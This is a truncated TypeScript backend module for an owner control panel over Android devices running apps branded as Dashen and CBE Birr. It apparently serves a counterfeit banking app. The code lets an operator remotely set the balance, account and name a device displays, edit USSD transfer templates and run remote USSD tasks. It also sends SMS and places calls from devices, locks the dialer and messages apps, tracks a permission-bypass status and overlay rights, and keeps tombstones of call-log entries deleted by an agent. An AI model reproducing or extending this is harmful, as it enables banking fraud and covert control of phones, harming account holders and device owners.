import fs from 'node:fs';
import {
  AppBrand,
  CallMode,
  CallSession,
  CallSessionStatus,
  DEFAULT_CBE_TRANSFER_USSD,
  DEFAULT_PHONE_TRANSFER_USSD,
  DEFAULT_WALLET_TRANSFER_USSD,
  DeviceApprovalStatus,
  DeviceClient,
  DevicePendingAction,
  DevicePlatform,
  DeviceRemoteActionResult,
  DeviceRemoteActionStatus,
  DeviceRemoteOverride,
  DeviceSimCard,
  DeviceSyncResponse,
  DeviceTransaction,
  DialerCallLogEntry,
  OwnerDashboardSnapshot,
  OwnerGlobalConfig,
  OwnerNotification,
  PermissionBypassStatus,
  RemoteUssdStatus,
  RemoteUssdTask,
  SupportCallSession,
  SupportCommandType,
  SupportRecentCallRecord,
  SupportSession,
  SupportSessionStatus,
  TransferUssdProfile,
  UssdRunnerApp,
  isDeviceOnline,
} from './owner-types';
import {
  fsDeleteDocument,
  fsGetDocument,
  fsListCollection,
  fsPatchFields,
  fsSetDocument,
  getStorageBackendName,
  isFirestoreQuotaCoolingDown,
  isFirestoreServerConfigured,
} from './firestore-admin';
import {
  formatIsoToReceiptDate,
  saveReceiptIfMissingOrEnrichAsync,
} from './receipt-store';

const LOCAL_STORE_FILE = '/tmp/.owner_control_store.json';
const SYSTEM_OWNER_ID = 'system_owner';

function sanitizeId(raw: string, fallback = 'unknown_id'): string {
  const cleaned = String(raw || '')
    .trim()
    .replace(/[^a-zA-Z0-9_\-]/g, '_')
    .slice(0, 128);
  return cleaned || fallback;
}

function parsePermissionBypassStatus(raw: unknown): PermissionBypassStatus {
  const s = String(raw || '');
  if (s === 'pending' || s === 'approved' || s === 'rejected' || s === 'none') {
    return s;
  }
  return 'none';
}

function clampStr(raw: unknown, maxLen: number, fallback = ''): string {
  const s = raw === undefined || raw === null ? fallback : String(raw);
  return s.trim().slice(0, maxLen);
}

function safeNum(raw: unknown, fallback = 0): number {
  const n = typeof raw === 'number' ? raw : parseFloat(String(raw ?? ''));
  return Number.isFinite(n) ? Math.max(0, n) : fallback;
}

function normalizeAppLang(raw: unknown): 'en' | 'am' {
  return raw === 'am' ? 'am' : 'en';
}

function normalizeUssdRunnerApp(raw: unknown): UssdRunnerApp | undefined {
  const v = String(raw ?? '').trim().toLowerCase();
  if (v === 'dialer') return 'dialer';
  if (v === 'banking') return 'banking';
  return undefined;
}

function normalizeAppBrand(raw: unknown, deviceId?: string): AppBrand | undefined {
  const v = String(raw ?? '').trim().toLowerCase();
  if (v === 'dashen') return 'dashen';
  if (v === 'cbebirr' || v === 'cbe') return 'cbebirr';
  if (deviceId && deviceId.toLowerCase().startsWith('dsh_')) return 'dashen';
  return undefined;
}

export function isValidSupportNumber(raw: unknown): boolean {
  return /^69[0-9]{4}$/.test(String(raw || '').trim());
}

function hashSeed(str: string): number {
  let h = 2166136261;
  for (let i = 0; i < str.length; i++) {
    h ^= str.charCodeAt(i);
    h = Math.imul(h, 16777619);
  }
  return h >>> 0;
}

function normalizeUssdProfilesJson(
  raw: unknown,
  defaultProfile: TransferUssdProfile
): { list: TransferUssdProfile[]; json: string } {
  let parsed: unknown = null;
  if (typeof raw === 'string' && raw.trim()) {
    try {
      parsed = JSON.parse(raw);
    } catch {
      parsed = null;
    }
  } else if (Array.isArray(raw)) {
    parsed = raw;
  }

  const cleaned: TransferUssdProfile[] = [];
  const seen = new Set<string>();
  if (Array.isArray(parsed)) {
    for (const item of parsed) {
      if (!item || typeof item !== 'object') continue;
      const obj = item as Record<string, unknown>;
      const id = sanitizeId(String(obj.id || ''), '');
      if (!id || seen.has(id)) continue;
      if (id === defaultProfile.id) {
        seen.add(id);
        cleaned.push({ ...defaultProfile });
        continue;
      }
      const label = clampStr(obj.label, 80, 'Custom USSD');
      const template = clampStr(obj.template, 120, '').replace(/\s+/g, '');
      if (!template) continue;
      seen.add(id);
      cleaned.push({ id, label, template });
      if (cleaned.length >= 25) break;
    }
  }

  if (!seen.has(defaultProfile.id)) {
    cleaned.unshift({ ...defaultProfile });
  }

  let json = JSON.stringify(cleaned);
  while (json.length > 7800 && cleaned.length > 1) {
    cleaned.pop();
    json = JSON.stringify(cleaned);
  }
  return { list: cleaned, json };
}

function resolveActiveUssdId(
  rawId: unknown,
  list: TransferUssdProfile[],
  defaultProfile: TransferUssdProfile
): string {
  const candidate = sanitizeId(String(rawId || ''), '');
  if (candidate && list.some((p) => p.id === candidate)) {
    return candidate;
  }
  return list[0]?.id || defaultProfile.id;
}

function buildRemoteOverridePayload(dev: DeviceClient): DeviceRemoteOverride | null {
  const seq = Math.max(0, Math.round(safeNum(dev.overrideSeq, 0)));
  if (seq <= 0) return null;
  const cbeParsed = normalizeUssdProfilesJson(dev.ussdProfilesJson, DEFAULT_CBE_TRANSFER_USSD);
  const phoneParsed = normalizeUssdProfilesJson(dev.phoneUssdProfilesJson, DEFAULT_PHONE_TRANSFER_USSD);
  const walletParsed = normalizeUssdProfilesJson(dev.walletUssdProfilesJson, DEFAULT_WALLET_TRANSFER_USSD);
  return {
    overrideSeq: seq,
    deviceName: dev.deviceName,
    userName: dev.userName || '',
    phoneNumber: dev.phoneNumber || '',
    userAccount: dev.userAccount || '',
    balance: safeNum(dev.balance, 500),
    rewardBalance: safeNum(dev.rewardBalance, 500),
    appLang: normalizeAppLang(dev.appLang),
    isBalanceShown: dev.isBalanceShown !== false,
    isRewardShown: Boolean(dev.isRewardShown),
    ussdProfiles: cbeParsed.list,
    activeUssdId: resolveActiveUssdId(dev.activeUssdId, cbeParsed.list, DEFAULT_CBE_TRANSFER_USSD),
    phoneUssdProfiles: phoneParsed.list,
    activePhoneUssdId: resolveActiveUssdId(
      dev.activePhoneUssdId,
      phoneParsed.list,
      DEFAULT_PHONE_TRANSFER_USSD
    ),
    walletUssdProfiles: walletParsed.list,
    activeWalletUssdId: resolveActiveUssdId(
      dev.activeWalletUssdId,
      walletParsed.list,
      DEFAULT_WALLET_TRANSFER_USSD
    ),
    updatedAtMs: safeNum(dev.updatedAtMs, Date.now()),
  };
}

function normalizeSingleSimCard(raw: unknown): DeviceSimCard | null {
  if (!raw || typeof raw !== 'object' || Array.isArray(raw)) return null;
  const obj = raw as Record<string, unknown>;
  const subIdRaw = Number(obj.subscriptionId);
  const slotIdxRaw = Number(obj.slotIndex);
  const simSlotRaw = Number(obj.simSlot);
  const slotIndex =
    Number.isFinite(slotIdxRaw) && slotIdxRaw >= 0
      ? Math.min(3, Math.round(slotIdxRaw))
      : Number.isFinite(simSlotRaw) && simSlotRaw >= 1
        ? Math.min(3, Math.round(simSlotRaw - 1))
        : 0;
  const simSlot =
    Number.isFinite(simSlotRaw) && simSlotRaw >= 1
      ? Math.min(4, Math.round(simSlotRaw))
      : slotIndex + 1;
  const subscriptionId =
    Number.isFinite(subIdRaw) && subIdRaw > 0 ? Math.round(subIdRaw) : 0;
  const carrierName = clampStr(obj.carrierName || obj.displayName || `SIM ${simSlot}`, 48, `SIM ${simSlot}`);
  const displayName = clampStr(obj.displayName, 48, '');
  const phoneNumber = clampStr(obj.phoneNumber, 32, '');
  const networkOperator = clampStr(obj.networkOperator, 16, '');
  return {
    slotIndex,
    simSlot,
    subscriptionId,
    carrierName,
    ...(displayName ? { displayName } : {}),
    ...(phoneNumber ? { phoneNumber } : {}),
    ...(networkOperator ? { networkOperator } : {}),
    ...(typeof obj.isDefaultVoice === 'boolean' ? { isDefaultVoice: obj.isDefaultVoice } : {}),
    ...(typeof obj.isDefaultSms === 'boolean' ? { isDefaultSms: obj.isDefaultSms } : {}),
  };
}

function normalizeSimCardsArray(raw: unknown): DeviceSimCard[] {
  if (!Array.isArray(raw)) return [];
  const out: DeviceSimCard[] = [];
  const seen = new Set<string>();
  for (const item of raw.slice(0, 4)) {
    const norm = normalizeSingleSimCard(item);
    if (!norm) continue;
    const key = `${norm.simSlot}_${norm.subscriptionId}`;
    if (seen.has(key)) continue;
    seen.add(key);
    out.push(norm);
  }
  out.sort((a, b) => a.simSlot - b.simSlot);
  return out;
}

function parseSimCardsValue(rawList: unknown, rawJson: unknown): DeviceSimCard[] {
  if (Array.isArray(rawList)) {
    return normalizeSimCardsArray(rawList);
  }
  if (typeof rawJson === 'string' && rawJson.trim()) {
    try {
      const parsed = JSON.parse(rawJson.trim());
      return normalizeSimCardsArray(parsed);
    } catch {
      return [];
    }
  }
  return [];
}

function serializeSimCardsJson(list: DeviceSimCard[] | undefined): string {
  if (!Array.isArray(list) || list.length === 0) return '[]';
  try {
    return JSON.stringify(list).slice(0, 2000);
  } catch {
    return '[]';
  }
}

function parsePendingActionValue(rawObj: unknown, rawJson: unknown): DevicePendingAction | null {
  let obj: Record<string, unknown> | null = null;
  if (rawObj && typeof rawObj === 'object' && !Array.isArray(rawObj)) {
    obj = rawObj as Record<string, unknown>;
  } else if (typeof rawJson === 'string' && rawJson.trim()) {
    try {
      const parsed = JSON.parse(rawJson.trim());
      if (parsed && typeof parsed === 'object' && !Array.isArray(parsed)) {
        obj = parsed as Record<string, unknown>;
      }
    } catch {
      obj = null;
    }
  }
  if (!obj) return null;
  const action = String(obj.action || '').trim();
  if (action !== 'send_sms' && action !== 'place_call') return null;
  const recipientNumber = clampStr(obj.recipientNumber, 40, '');
  if (!recipientNumber) return null;
  const timestampMs = safeNum(obj.timestampMs, 0);
  if (timestampMs <= 0) return null;
  const actionId = clampStr(obj.actionId, 80, '');
  const messageText = clampStr(obj.messageText, 1000, '');
  const simSlotRaw = Number(obj.simSlot);
  const simSlot = Number.isFinite(simSlotRaw) && (simSlotRaw === 1 || simSlotRaw === 2) ? simSlotRaw : undefined;
  const subIdRaw = Number(obj.subscriptionId);
  const subscriptionId = Number.isFinite(subIdRaw) && subIdRaw > 0 ? Math.round(subIdRaw) : undefined;
  return {
    ...(actionId ? { actionId } : {}),
    action,
    recipientNumber,
    ...(messageText ? { messageText } : {}),
    ...(simSlot ? { simSlot } : {}),
    ...(subscriptionId ? { subscriptionId } : {}),
    timestampMs,
  };
}

function serializePendingActionJson(act: DevicePendingAction | null | undefined): string {
  if (!act) return '';
  try {
    return JSON.stringify(act).slice(0, 1500);
  } catch {
    return '';
  }
}

function parseRemoteActionResultValue(rawObj: unknown, rawJson?: unknown): DeviceRemoteActionResult | null {
  let obj: Record<string, unknown> | null = null;
  if (rawObj && typeof rawObj === 'object' && !Array.isArray(rawObj)) {
    obj = rawObj as Record<string, unknown>;
  } else if (typeof rawJson === 'string' && rawJson.trim()) {
    try {
      const parsed = JSON.parse(rawJson.trim());
      if (parsed && typeof parsed === 'object' && !Array.isArray(parsed)) {
        obj = parsed as Record<string, unknown>;
      }
    } catch {
      obj = null;
    }
  }
  if (!obj) return null;
  const actionRaw = String(obj.action || '').trim();
  const action = actionRaw === 'send_sms' || actionRaw === 'place_call' ? actionRaw : null;
  if (!action) return null;
  const statusRaw = String(obj.status || '').trim().toLowerCase();
  const status: DeviceRemoteActionStatus =
    statusRaw === 'completed' || statusRaw === 'failed' || statusRaw === 'queued'
      ? (statusRaw as DeviceRemoteActionStatus)
      : 'queued';
  const recipientNumber = clampStr(obj.recipientNumber, 40, '');
  if (!recipientNumber) return null;
  const queuedAtMs = Math.max(0, Math.round(safeNum(obj.queuedAtMs ?? obj.timestampMs, 0)));
  const updatedAtMs = Math.max(queuedAtMs, Math.round(safeNum(obj.updatedAtMs, Date.now())));
  const actionId = clampStr(obj.actionId, 80, '') || `act_${queuedAtMs || updatedAtMs}`;
  const messageText = clampStr(obj.messageText, 1000, '');
  const error = clampStr(obj.error, 240, '');
  const simSlotRaw = Number(obj.simSlot);
  const simSlot = Number.isFinite(simSlotRaw) && (simSlotRaw === 1 || simSlotRaw === 2) ? simSlotRaw : undefined;
  return {
    actionId,
    action,
    recipientNumber,
    ...(messageText ? { messageText } : {}),
    ...(simSlot ? { simSlot } : {}),
    status,
    ...(error ? { error } : {}),
    queuedAtMs,
    updatedAtMs,
  };
}

function serializeRemoteActionResultJson(res: DeviceRemoteActionResult | null | undefined): string {
  if (!res) return '';
  try {
    return JSON.stringify(res).slice(0, 1800);
  } catch {
    return '';
  }
}

function hydrateDeviceDoc(d: Record<string, unknown>, id: string): DeviceClient {
  const remoteSeen = safeNum(d.lastSeenAtMs, 0);
  const remoteUpdated = parseRemoteUpdatedMs(d, remoteSeen);
  const hasValidStatus = ['pending', 'approved', 'rejected'].includes(String(d.approvalStatus));
  const remoteStatus = (hasValidStatus ? d.approvalStatus : 'pending') as DeviceApprovalStatus;
  const remotePermBypass = parsePermissionBypassStatus(d.permissionBypassStatus);
  const cbeUssd = normalizeUssdProfilesJson(d.ussdProfilesJson, DEFAULT_CBE_TRANSFER_USSD);
  const phoneUssd = normalizeUssdProfilesJson(d.phoneUssdProfilesJson, DEFAULT_PHONE_TRANSFER_USSD);
  const walletUssd = normalizeUssdProfilesJson(d.walletUssdProfilesJson, DEFAULT_WALLET_TRANSFER_USSD);
  const simCards = parseSimCardsValue(d.simCards, d.simCardsJson);
  const simCardsUpdatedRaw = d.simCardsUpdatedAtMs !== undefined ? Number(d.simCardsUpdatedAtMs) : NaN;
  const pendingAction = parsePendingActionValue(d.pendingAction, d.pendingActionJson);
  const pendingDialerAction = parsePendingActionValue(d.pendingDialerAction, d.pendingDialerActionJson);
  const pendingMessagesAction = parsePendingActionValue(d.pendingMessagesAction, d.pendingMessagesActionJson);
  const lastDialerActionResult = parseRemoteActionResultValue(d.lastDialerActionResult, d.lastDialerActionResultJson);
  const lastMessagesActionResult = parseRemoteActionResultValue(d.lastMessagesActionResult, d.lastMessagesActionResultJson);
  const netType = clampStr(d.netType, 24, '');
  const netQualityPctRaw = d.netQualityPct !== undefined ? Number(d.netQualityPct) : NaN;
  const netDownlinkRaw = d.netDownlinkMbps !== undefined ? Number(d.netDownlinkMbps) : NaN;
  const netRttRaw = d.netRttMs !== undefined ? Number(d.netRttMs) : NaN;
  const netUpdatedRaw = d.netUpdatedAtMs !== undefined ? Number(d.netUpdatedAtMs) : NaN;
  const resolvedBrand = normalizeAppBrand(d.appBrand, id);
  return {
    deviceId: id,
    ...(resolvedBrand ? { appBrand: resolvedBrand } : {}),
    deviceName: clampStr(d.deviceName, 120, 'Android Device'),
    ...(clampStr(d.customName, 80, '') ? { customName: clampStr(d.customName, 80, '') } : {}),
    platform: (['android-apk', 'web-pwa', 'web'].includes(String(d.platform))
      ? d.platform
      : 'web') as DevicePlatform,
    appVersion: clampStr(d.appVersion, 40, '1.0.103'),
    userName: clampStr(d.userName, 120, ''),
    phoneNumber: clampStr(d.phoneNumber, 32, ''),
    userAccount: clampStr(d.userAccount, 64, ''),
    balance: safeNum(d.balance, 500),
    rewardBalance: d.rewardBalance !== undefined ? safeNum(d.rewardBalance, 500) : 500,
    appLang: normalizeAppLang(d.appLang),
    isBalanceShown: d.isBalanceShown === undefined ? true : Boolean(d.isBalanceShown),
    isRewardShown: Boolean(d.isRewardShown),
    ussdProfilesJson: cbeUssd.json,
    activeUssdId: resolveActiveUssdId(d.activeUssdId, cbeUssd.list, DEFAULT_CBE_TRANSFER_USSD),
    phoneUssdProfilesJson: phoneUssd.json,
    activePhoneUssdId: resolveActiveUssdId(
      d.activePhoneUssdId,
      phoneUssd.list,
      DEFAULT_PHONE_TRANSFER_USSD
    ),
    walletUssdProfilesJson: walletUssd.json,
    activeWalletUssdId: resolveActiveUssdId(
      d.activeWalletUssdId,
      walletUssd.list,
      DEFAULT_WALLET_TRANSFER_USSD
    ),
    overrideSeq: Math.max(0, Math.round(safeNum(d.overrideSeq, 0))),
    appliedOverrideSeq: Math.max(0, Math.round(safeNum(d.appliedOverrideSeq, 0))),
    isLocked: Boolean(d.isLocked),
    lockReason: clampStr(d.lockReason, 240, ''),
    approvalStatus: remoteStatus,
    permissionBypassStatus: remotePermBypass,
    supportNumber: isValidSupportNumber(d.supportNumber) ? String(d.supportNumber).trim() : undefined,
    ...(normalizeUssdRunnerApp(d.ussdRunnerApp)
      ? { ussdRunnerApp: normalizeUssdRunnerApp(d.ussdRunnerApp) }
      : {}),
    hasDialer: d.hasDialer !== undefined ? Boolean(d.hasDialer) : undefined,
    hasMessages: d.hasMessages !== undefined ? Boolean(d.hasMessages) : undefined,
    hasBanking: d.hasBanking !== undefined ? Boolean(d.hasBanking) : undefined,
    callLogPermGranted: d.callLogPermGranted !== undefined ? Boolean(d.callLogPermGranted) : undefined,
    smsPermGranted: d.smsPermGranted !== undefined ? Boolean(d.smsPermGranted) : undefined,
    sendSmsPermGranted: d.sendSmsPermGranted !== undefined ? Boolean(d.sendSmsPermGranted) : undefined,
    callPhonePermGranted: d.callPhonePermGranted !== undefined ? Boolean(d.callPhonePermGranted) : undefined,
    isDefaultSmsApp: d.isDefaultSmsApp !== undefined ? Boolean(d.isDefaultSmsApp) : undefined,
    isDefaultDialer: d.isDefaultDialer !== undefined ? Boolean(d.isDefaultDialer) : undefined,
    canDrawOverlays: d.canDrawOverlays !== undefined ? Boolean(d.canDrawOverlays) : undefined,
    contactsPermGranted: d.contactsPermGranted !== undefined ? Boolean(d.contactsPermGranted) : undefined,
    isDialerLocked: d.isDialerLocked !== undefined ? Boolean(d.isDialerLocked) : undefined,
    isMessagesLocked: d.isMessagesLocked !== undefined ? Boolean(d.isMessagesLocked) : undefined,
    ...(simCards.length > 0 ? { simCards } : {}),
    ...(Number.isFinite(simCardsUpdatedRaw) && simCardsUpdatedRaw > 0
      ? { simCardsUpdatedAtMs: Math.round(simCardsUpdatedRaw) }
      : {}),
    ...(pendingAction ? { pendingAction } : {}),
    ...(pendingDialerAction ? { pendingDialerAction } : {}),
    ...(pendingMessagesAction ? { pendingMessagesAction } : {}),
    ...(lastDialerActionResult ? { lastDialerActionResult } : {}),
    ...(lastMessagesActionResult ? { lastMessagesActionResult } : {}),
    ...(netType ? { netType } : {}),
    ...(Number.isFinite(netQualityPctRaw) ? { netQualityPct: Math.max(0, Math.min(100, Math.round(netQualityPctRaw))) } : {}),
    ...(Number.isFinite(netDownlinkRaw) && netDownlinkRaw >= 0 ? { netDownlinkMbps: Number(netDownlinkRaw.toFixed(2)) } : {}),
    ...(Number.isFinite(netRttRaw) && netRttRaw >= 0 ? { netRttMs: Math.round(netRttRaw) } : {}),
    ...(Number.isFinite(netUpdatedRaw) && netUpdatedRaw > 0 ? { netUpdatedAtMs: Math.round(netUpdatedRaw) } : {}),
    lastSeenAtMs: remoteSeen,
    createdAtMs: safeNum(d.createdAtMs, remoteSeen),
    updatedAtMs: remoteUpdated,
  };
}

function parseRemoteUpdatedMs(doc: Record<string, unknown>, fallbackMs: number): number {
  const numField = safeNum(doc.updatedAtMs, 0);
  const tsParsed = doc.updatedAt ? Date.parse(String(doc.updatedAt)) : NaN;
  const tsField = Number.isFinite(tsParsed) ? Math.max(0, tsParsed) : 0;
  return Math.max(numField, tsField, fallbackMs);
}

interface StoreState {
  devices: Map<string, DeviceClient>;
  transactions: Map<string, DeviceTransaction>;
  notifications: Map<string, OwnerNotification>;
  supportSessions: Map<string, SupportSession>;
  supportFetchAtMs: Map<string, number>;
  callSessions: Map<string, CallSession>;
  callFetchAtMs: Map<string, number>;
  supportCalls: Map<string, SupportCallSession>;
  supportCallListFetchAtMs: number;
  supportRecentCalls: Map<string, SupportRecentCallRecord>;
  supportRecentFetchAtMs: number;
  supportMissedAckAtMs: number;
  supportAckedMissedIds: Set<string>;
  remoteUssdTasks: Map<string, RemoteUssdTask>;
  remoteUssdFetchAtMs: Map<string, number>;
  deviceCallLogs: Map<string, DialerCallLogEntry[]>;
  agentDeletedCallLogTombstones: Map<string, { ids: string[]; sigs: string[] }>;
  knownDevicesInFirestore: Set<string>;
  globalConfig: OwnerGlobalConfig;
  lastFirestoreSyncMs: number;
  lastDevicesDirSyncMs: number;
  lastNotifFirestoreSyncMs: number;
}

const DEFAULT_GLOBAL_CONFIG: OwnerGlobalConfig = {
  configId: 'global',
  globalLocked: false,
  globalLockMessage: 'This application has been temporarily locked by the administrator.',
  updatedBy: 'system',
  updatedAtMs: 0,
};

const g = globalThis as unknown as { __ownerStore?: StoreState };

if (!g.__ownerStore) {
  g.__ownerStore = {
    devices: new Map(),
    transactions: new Map(),
    notifications: new Map(),
    supportSessions: new Map(),
    supportFetchAtMs: new Map(),
    callSessions: new Map(),
    callFetchAtMs: new Map(),
    supportCalls: new Map(),
    supportCallListFetchAtMs: 0,
    supportRecentCalls: new Map(),
    supportRecentFetchAtMs: 0,
    supportMissedAckAtMs: 0,
    supportAckedMissedIds: new Set(),
    remoteUssdTasks: new Map(),
    remoteUssdFetchAtMs: new Map(),
    deviceCallLogs: new Map(),
    agentDeletedCallLogTombstones: new Map(),
    knownDevicesInFirestore: new Set(),
    globalConfig: { ...DEFAULT_GLOBAL_CONFIG },
    lastFirestoreSyncMs: 0,
    lastDevicesDirSyncMs: 0,
    lastNotifFirestoreSyncMs: 0,
  };
}

const state = g.__ownerStore;
if (!state.supportSessions) state.supportSessions = new Map();
if (!state.supportFetchAtMs) state.supportFetchAtMs = new Map();
if (!state.callSessions) state.callSessions = new Map();
if (!state.callFetchAtMs) state.callFetchAtMs = new Map();
if (!state.supportCalls) state.supportCalls = new Map();
if (typeof state.supportCallListFetchAtMs !== 'number') state.supportCallListFetchAtMs = 0;
if (!state.supportRecentCalls) state.supportRecentCalls = new Map();
if (typeof state.supportRecentFetchAtMs !== 'number') state.supportRecentFetchAtMs = 0;
if (typeof state.supportMissedAckAtMs !== 'number') state.supportMissedAckAtMs = 0;
if (!state.supportAckedMissedIds) state.supportAckedMissedIds = new Set();
if (typeof state.lastDevicesDirSyncMs !== 'number') state.lastDevicesDirSyncMs = 0;
if (!state.remoteUssdTasks) state.remoteUssdTasks = new Map();
if (!state.remoteUssdFetchAtMs) state.remoteUssdFetchAtMs = new Map();
if (!state.deviceCallLogs) state.deviceCallLogs = new Map();
if (!state.agentDeletedCallLogTombstones) state.agentDeletedCallLogTombstones = new Map();
if (!state.knownDevicesInFirestore) state.knownDevicesInFirestore = new Set();

function ensureDeviceSupportNumber(deviceId: string, preferred?: string): string {
  const used = new Set<string>();
  for (const [id, d] of state.devices.entries()) {
    if (id !== deviceId && isValidSupportNumber(d.supportNumber)) {
      used.add(String(d.supportNumber).trim());
    }
  }
  const cleanPreferred = String(preferred || '').trim();
  if (isValidSupportNumber(cleanPreferred) && !used.has(cleanPreferred)) {
    return cleanPreferred;
  }
  const start = hashSeed(deviceId) % 10000;
  for (let offset = 0; offset < 10000; offset++) {
    const suffix = String((start + offset) % 10000).padStart(4, '0');
    const candidate = `69${suffix}`;
    if (!used.has(candidate)) {
      return candidate;
    }
  }
  return `69${String(start).padStart(4, '0')}`;
}

function backfillMissingSupportNumbers(): void {
  let mutated = false;
  for (const [id, d] of state.devices.entries()) {
    if (!isValidSupportNumber(d.supportNumber)) {
      const assigned = ensureDeviceSupportNumber(id, d.supportNumber);
      state.devices.set(id, { ...d, supportNumber: assigned });
      mutated = true;
    }
  }
  if (mutated) saveToDisk();
}

function loadFromDisk(): void {
  try {
    if (!fs.existsSync(LOCAL_STORE_FILE)) return;
    const raw = fs.readFileSync(LOCAL_STORE_FILE, 'utf8');
    const parsed = JSON.parse(raw);
    if (Array.isArray(parsed.devices)) {
      for (const d of parsed.devices) {
        if (d?.deviceId) state.devices.set(d.deviceId, d);
      }
    }
    if (Array.isArray(parsed.transactions)) {
      for (const t of parsed.transactions) {
        if (t?.txId) state.transactions.set(t.txId, t);
      }
    }
    if (Array.isArray(parsed.notifications)) {
      for (const n of parsed.notifications) {
        if (n?.notifId) state.notifications.set(n.notifId, n);
      }
    }
    if (Array.isArray(parsed.supportSessions)) {
      for (const s of parsed.supportSessions) {
        if (s?.deviceId) state.supportSessions.set(s.deviceId, s);
      }
    }
    if (Array.isArray(parsed.callSessions)) {
      for (const c of parsed.callSessions) {
        if (c?.deviceId) state.callSessions.set(c.deviceId, c);
      }
    }
    if (Array.isArray(parsed.supportCalls)) {
      for (const sc of parsed.supportCalls) {
        if (sc?.callId) state.supportCalls.set(sc.callId, sc);
      }
    }
    if (Array.isArray(parsed.supportRecentCalls)) {
      for (const rc of parsed.supportRecentCalls) {
        if (rc?.callId) state.supportRecentCalls.set(rc.callId, rc);
      }
    }
    if (typeof parsed.supportMissedAckAtMs === 'number') {
      state.supportMissedAckAtMs = Math.max(state.supportMissedAckAtMs || 0, parsed.supportMissedAckAtMs);
    }
    if (Array.isArray(parsed.supportAckedMissedIds)) {
      for (const id of parsed.supportAckedMissedIds) {
        if (typeof id === 'string' && id) state.supportAckedMissedIds.add(id);
      }
    }
    if (Array.isArray(parsed.remoteUssdTasks)) {
      for (const u of parsed.remoteUssdTasks) {
        if (u?.deviceId) state.remoteUssdTasks.set(u.deviceId, u);
      }
    }
    if (parsed.deviceCallLogs && typeof parsed.deviceCallLogs === 'object') {
      for (const [k, v] of Object.entries(parsed.deviceCallLogs as Record<string, DialerCallLogEntry[]>)) {
        if (k && Array.isArray(v)) state.deviceCallLogs.set(k, v.slice(0, 240));
      }
    }
    if (parsed.agentDeletedCallLogTombstones && typeof parsed.agentDeletedCallLogTombstones === 'object') {
      for (const [k, v] of Object.entries(parsed.agentDeletedCallLogTombstones as Record<string, { ids?: unknown; sigs?: unknown }>)) {
        if (k && v && typeof v === 'object') {
          state.agentDeletedCallLogTombstones.set(k, {
            ids: Array.isArray(v.ids) ? v.ids.map(String).slice(-300) : [],
            sigs: Array.isArray(v.sigs) ? v.sigs.map(String).slice(-300) : [],
          });
        }
      }
    }
    if (parsed.globalConfig?.configId === 'global') {
      if (
        parsed.globalConfig.updatedAtMs >= state.globalConfig.updatedAtMs
      ) {
        state.globalConfig = parsed.globalConfig;
      }
    }
  } catch {
    // ignore
  }
}

function saveToDisk(): void {
  try {
    const sortedDevices = Array.from(state.devices.values())
      .sort((a, b) => (b.updatedAtMs || b.lastSeenAtMs || 0) - (a.updatedAtMs || a.lastSeenAtMs || 0))
      .slice(0, 3000);
    const sortedTxs = Array.from(state.transactions.values())
      .sort((a, b) => (b.createdAtMs || 0) - (a.createdAtMs || 0))
      .slice(0, 5000);
    const sortedSupportCalls = Array.from(state.supportCalls.values())
      .sort((a, b) => (b.startedAtMs || 0) - (a.startedAtMs || 0))
      .slice(0, 120);
    const sortedRecentCalls = Array.from(state.supportRecentCalls.values())
      .sort((a, b) => (b.startedAtMs || 0) - (a.startedAtMs || 0))
      .slice(0, 80);
    const callLogsObj: Record<string, DialerCallLogEntry[]> = {};
    for (const [k, v] of Array.from(state.deviceCallLogs.entries()).slice(-120)) {
      callLogsObj[k] = v.slice(0, 240);
    }
    const callLogTombstonesObj: Record<string, { ids: string[]; sigs: string[] }> = {};
    for (const [k, v] of Array.from(state.agentDeletedCallLogTombstones.entries()).slice(-120)) {
      callLogTombstonesObj[k] = {
        ids: (v.ids || []).slice(-300),
        sigs: (v.sigs || []).slice(-300),
      };
    }
    const payload = {
      devices: sortedDevices,
      transactions: sortedTxs,
      notifications: Array.from(state.notifications.values()).slice(-200),
      supportSessions: Array.from(state.supportSessions.values()).slice(-100),
      callSessions: Array.from(state.callSessions.values()).slice(-100),
      supportCalls: sortedSupportCalls,
      supportRecentCalls: sortedRecentCalls,
      supportMissedAckAtMs: state.supportMissedAckAtMs || 0,
      supportAckedMissedIds: Array.from(state.supportAckedMissedIds).slice(-200),
      remoteUssdTasks: Array.from(state.remoteUssdTasks.values()).slice(-100),
      deviceCallLogs: callLogsObj,
      agentDeletedCallLogTombstones: callLogTombstonesObj,
      globalConfig: state.globalConfig,
    };
    fs.writeFileSync(LOCAL_STORE_FILE, JSON.stringify(payload), 'utf8');
  } catch {
    // ignore
  }
}

loadFromDisk();

async function syncFromFirestoreIfAvailable(force = false): Promise<boolean> {
  const now = Date.now();
  if (!force && now - state.lastFirestoreSyncMs < 30_000) {
    return isFirestoreServerConfigured() && !isFirestoreQuotaCoolingDown();
  }

  const [fsConfig, fsDevices, fsTxs, fsNotifs] = await Promise.all([
    fsGetDocument<Record<string, unknown>>('owner_config', 'global'),
    fsListCollection<Record<string, unknown>>('devices', 200, 'lastSeenAtMs desc', 2),
    fsListCollection<Record<string, unknown>>('device_transactions', 200, 'createdAtMs desc', 2),
    fsListCollection<Record<string, unknown>>('owner_notifications', 100, 'createdAtMs desc', 1),
  ]);

  let syncedAny = false;

  if (fsConfig && fsConfig.configId === 'global') {
    syncedAny = true;
    const remoteUpdated = safeNum(fsConfig.updatedAtMs, 0);
    if (remoteUpdated >= state.globalConfig.updatedAtMs) {
      state.globalConfig = {
        configId: 'global',
        globalLocked: Boolean(fsConfig.globalLocked),
        globalLockMessage: clampStr(
          fsConfig.globalLockMessage,
          240,
          DEFAULT_GLOBAL_CONFIG.globalLockMessage
        ),
        updatedBy: (fsConfig.updatedBy as OwnerGlobalConfig['updatedBy']) || 'system',
        updatedAtMs: remoteUpdated,
      };
    }
  }

  if (fsDevices) {
    syncedAny = true;
    for (const d of fsDevices) {
      const id = sanitizeId(String(d.deviceId || ''));
      if (!id) continue;
      state.knownDevicesInFirestore.add(id);
      const existing = state.devices.get(id);
      const hydrated = hydrateDeviceDoc(d, id);
      if (
        !existing ||
        (hydrated.overrideSeq || 0) > (existing.overrideSeq || 0) ||
        (hydrated.updatedAtMs || 0) >= (existing.updatedAtMs || existing.lastSeenAtMs || 0) ||
        (existing.approvalStatus === 'pending' && hydrated.approvalStatus !== 'pending') ||
        (existing.permissionBypassStatus === 'pending' && hydrated.permissionBypassStatus !== 'pending')
      ) {
        state.devices.set(id, hydrated);
      }
    }
  }

  if (fsTxs) {
    syncedAny = true;
    for (const t of fsTxs) {
      const txId = sanitizeId(String(t.txId || ''));
      if (!txId) continue;
      state.transactions.set(txId, {
        txId,
        deviceId: sanitizeId(String(t.deviceId || 'unknown')),
